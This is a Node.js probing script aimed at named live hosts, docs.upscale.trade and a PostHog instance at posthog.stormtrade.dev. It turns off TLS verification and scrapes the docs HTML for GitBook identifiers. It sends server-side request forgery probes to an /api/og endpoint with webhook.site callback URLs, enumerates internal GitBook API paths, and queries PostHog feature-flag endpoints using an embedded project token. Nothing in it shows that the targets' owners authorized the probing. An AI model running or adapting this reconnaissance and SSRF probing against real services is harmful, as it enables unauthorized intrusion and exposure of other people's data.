const https=require('https');
function req(url,opts={}){return new Promise(res=>{
 const u=new URL(url); const h=Object.assign({'user-agent':'Mozilla/5.0','accept':'*/*'},opts.headers||{});
 const r=https.request({hostname:u.hostname,port:u.port||443,path:u.pathname+u.search,method:opts.method||'GET',headers:h,rejectUnauthorized:false},x=>{
  let b=''; x.on('data',d=>b+=d); x.on('end',()=>res({url,status:x.statusCode,headers:x.headers,body:b}));});
 r.on('error',e=>res({url,status:'ERR',err:String(e).slice(0,100)})); r.setTimeout(15000,()=>{r.destroy();res({url,status:'TIMEOUT'})}); r.end(opts.body);});}
const pick=h=>{const o={};for(const k of ['content-type','content-length','location','cache-control','x-nextjs-cache','cf-cache-status'])if(h[k]!==undefined)o[k]=String(h[k]).slice(0,90);return o;};
const WH='1eaa1093-526b-4f42-b4c7-7ff468a48690';
(async()=>{
 const out=[]; const add=(tag,r)=>{out.push({tag,status:r.status,headers:pick(r.headers||{}),len:(r.body||'').length,snip:(r.body||'').slice(0,120).replace(/\n/g,' ')});};
 // docs HTML metadata
 let r=await req('https://docs.upscale.trade/'); const b=r.body||'';
 const m=[]; for(const re of [/(space|spaceId|space_id)[\"']?\s*[:=]\s*[\"']([A-Za-z0-9_-]{6,})/gi,/(opendoc|gitbook)[A-Za-z0-9_\/.:-]{0,60}/gi,/https:\/\/[a-z0-9.-]+\.(vercel\.app|gitbook\.io|gitbook\.com)[^\"' )]*/gi]){const mm=b.match(re);if(mm)m.push(...mm.slice(0,6).map(s=>String(s).slice(0,100)));} 
 add('docs-html',r); out.push({tag:'docs-meta',marks:[...new Set(m)].slice(0,10).join(' | ')});
 const og=[['og-pc','?previewContent=test'],['og-content','?content=test'],['og-url','?url='+encodeURIComponent('https://webhook.site/'+WH+'/ogurl')],['og-image','?image='+encodeURIComponent('https://webhook.site/'+WH+'/ogimg')],['og-td','?title=test&description=desc'],['og-path','?path=/']];
 for(const [tag,q] of og){const rr=await req('https://docs.upscale.trade/api/og'+q);add(tag,rr);await new Promise(z=>setTimeout(z,2500));}
 // POST og with json
 const rp=await req('https://docs.upscale.trade/api/og',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({content:'test',url:'https://webhook.site/'+WH+'/ogpost'})});add('og-post',rp);
 // gitbook internal
 for(const p of ['/~gitbook/api/v1/spaces','/~gitbook/api/spaces/','/~gitbook/api/config','/~gitbook/v1']){const rr=await req('https://docs.upscale.trade'+p,{headers:{accept:'application/json'}});add('gb'+p,rr);await new Promise(z=>setTimeout(z,2500));}
 // posthog decide
 const ph=await req('https://posthog.stormtrade.dev/decide?v=3',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({token:'phc_c1b08d2444fcd42d6377e71e0909187c',distinct_id:'kuro-probe-r5'})});add('ph-decide',ph);
 const phf=await req('https://posthog.stormtrade.dev/api/feature_flag/local_evaluation?token=phc_c1b08d2444fcd42d6377e71e0909187c');add('ph-local',phf);
 console.log('PLATFORM3 '+JSON.stringify(out,null,1));
})();
